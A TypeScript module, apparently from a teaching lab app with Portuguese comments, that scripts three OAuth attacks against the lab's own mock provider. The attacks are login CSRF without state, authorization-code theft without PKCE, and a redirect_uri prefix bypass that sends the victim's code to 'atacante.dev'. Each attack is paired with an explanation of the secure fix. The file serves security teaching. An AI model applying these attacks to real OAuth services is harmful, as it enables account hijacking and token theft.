import type { AttackScript } from '../../components/ModulePage';
import { call } from '../../lib/api';
import type { LabMode } from '../../lib/lab-mode';

type Log = (line: string) => void;

interface Start {
  /** Para onde o site mandaria o navegador (a tela do LabID). */
  authorizeUrl: string;
  /** Os parâmetros que o site pôs nesse endereço: client_id, redirect_uri, state, code_challenge... */
  params: Record<string, string>;
}

/** O clique em "Entrar com LabID": o servidor do app prepara o pedido ao provedor. */
export async function startLogin(mode: LabMode): Promise<Start> {
  const res = await call<{ authorizeUrl: string }>(mode, '/oauth/start', { method: 'POST' });
  if (!res.ok) throw new Error(`não foi possível iniciar o login (${res.status})`);
  const query = res.body.authorizeUrl.split('?')[1] ?? '';
  return { authorizeUrl: res.body.authorizeUrl, params: Object.fromEntries(new URLSearchParams(query)) };
}

/** O "Autorizar" na tela do LabID, logado como `account`. */
async function authorize(params: Record<string, string>, account: 'ana' | 'atacante') {
  const res = await fetch('/api/provider/authorize', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ ...params, account }),
  });
  return { status: res.status, body: (await res.json()) as { redirect?: string; error?: string; message?: string } };
}

/** Abre o link de retorno (callback) pedindo JSON, como os testes da API fazem. */
async function openCallback(redirect: string) {
  const url = new URL(redirect);
  const res = await fetch(url.pathname + url.search, { headers: { Accept: 'application/json' } });
  return { status: res.status, body: (await res.json()) as { user?: { email: string }; error?: string; message?: string } };
}

const show = (params: Record<string, string>) =>
  ['state', 'code_challenge'].map((k) => `${k}=${params[k] ? params[k].slice(0, 10) + '…' : '(ausente)'}`).join(' ');

export const oauthAttacks: Record<string, AttackScript> = {
  'oauth-csrf': {
    explain: {
      vuln: 'Sem o parâmetro state, o callback aceita qualquer código. O atacante faz login com a conta DELE, para antes do fim e manda o link de retorno para a vítima: ela fica logada na conta do atacante, e o que salvar vai parar com ele.',
      secure: 'O site guarda um state aleatório num cookie httpOnly deste navegador e só aceita o código se o state voltar igual. O link preparado pelo atacante traz o state dele, que não bate com o da vítima.',
    },
    run: async (mode, log) => {
      log('1. o atacante inicia o login e autoriza com a conta DELE no LabID');
      const attacker = await startLogin(mode);
      const auth = await authorize(attacker.params, 'atacante');
      if (!auth.body.redirect) throw new Error(auth.body.message ?? `provedor respondeu ${auth.status}`);
      log(`   link de retorno do atacante: ${auth.body.redirect.slice(0, 90)}…`);

      log('2. a vítima está no meio do próprio login (o navegador dela tem o state dela)');
      await startLogin(mode);

      log('3. a vítima abre o link do atacante');
      const res = await openCallback(auth.body.redirect);
      log(`← ${res.status} ${JSON.stringify(res.body.user ?? res.body)}`);
      return res.body.user?.email === 'atacante@labid.dev'
        ? { verdict: 'exploited', summary: 'a vítima ficou logada na conta do atacante sem perceber.' }
        : { verdict: 'blocked', summary: res.body.message ?? `status ${res.status}` };
    },
  },

  'oauth-code-theft': {
    explain: {
      vuln: 'Sem PKCE, o código de autorização não fica preso a quem iniciou o login. Se ele vazar (log de proxy, histórico, Referer, app maliciosa), o atacante troca o código por um token da vítima.',
      secure: 'Com PKCE, o site guarda um segredo (code_verifier) e manda ao provedor só o SHA-256 dele. Na troca, o provedor exige o verifier: o código roubado sozinho não serve, e a tentativa queima o código.',
    },
    run: async (mode, log) => {
      const ana = await startLogin(mode);
      log(`a Ana inicia o login: ${show(ana.params)}`);
      const auth = await authorize(ana.params, 'ana');
      if (!auth.body.redirect) throw new Error(auth.body.message ?? `provedor respondeu ${auth.status}`);
      const code = new URL(auth.body.redirect).searchParams.get('code') ?? '';
      log(`o código da Ana vaza: ${code.slice(0, 12)}…`);

      log('o atacante troca o código no provedor, sem code_verifier');
      const res = await fetch('/api/provider/token', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          grant_type: 'authorization_code',
          code,
          client_id: ana.params.client_id,
          redirect_uri: ana.params.redirect_uri,
        }),
      });
      const token = (await res.json()) as { access_token?: string; message?: string };
      log(`← ${res.status} ${token.access_token ? 'access_token recebido' : (token.message ?? '')}`);
      if (!token.access_token) return { verdict: 'blocked', summary: token.message ?? `status ${res.status}` };

      const me = await fetch('/api/provider/userinfo', { headers: { Authorization: `Bearer ${token.access_token}` } });
      const who = (await me.json()) as { email?: string };
      log(`userinfo com o token roubado: ${who.email}`);
      return { verdict: 'exploited', summary: `o atacante tem um token do LabID em nome de ${who.email}.` };
    },
  },

  'oauth-redirect': {
    explain: {
      vuln: 'O cadastro do app no provedor aceita qualquer redirect_uri que COMECE com o endereço do site. "http://site@atacante.dev/" começa assim, mas o host de verdade é atacante.dev: o provedor entrega o código da vítima ao atacante.',
      secure: 'O cadastro tem um único endereço de retorno, comparado por igualdade exata. Qualquer outro é recusado, e o provedor nem redireciona.',
    },
    run: async (mode, log) => {
      const { authorizeUrl, params } = await startLogin(mode);
      const evil = `${new URL(authorizeUrl).origin}@atacante.dev/roubar`;
      log(`o atacante troca o redirect_uri por: ${evil}`);
      const res = await authorize({ ...params, redirect_uri: evil }, 'ana');
      if (!res.body.redirect) {
        log(`← ${res.status} ${res.body.message ?? ''}`);
        return { verdict: 'blocked', summary: res.body.message ?? `status ${res.status}` };
      }
      const target = new URL(res.body.redirect);
      log(`← 200: o provedor mandaria a Ana para ${target.host}${target.pathname}?code=${target.searchParams.get('code')?.slice(0, 10)}…`);
      return target.hostname === 'atacante.dev'
        ? { verdict: 'exploited', summary: 'o código da Ana seria entregue em atacante.dev.' }
        : { verdict: 'blocked', summary: `o retorno foi para ${target.host}` };
    },
  },
};
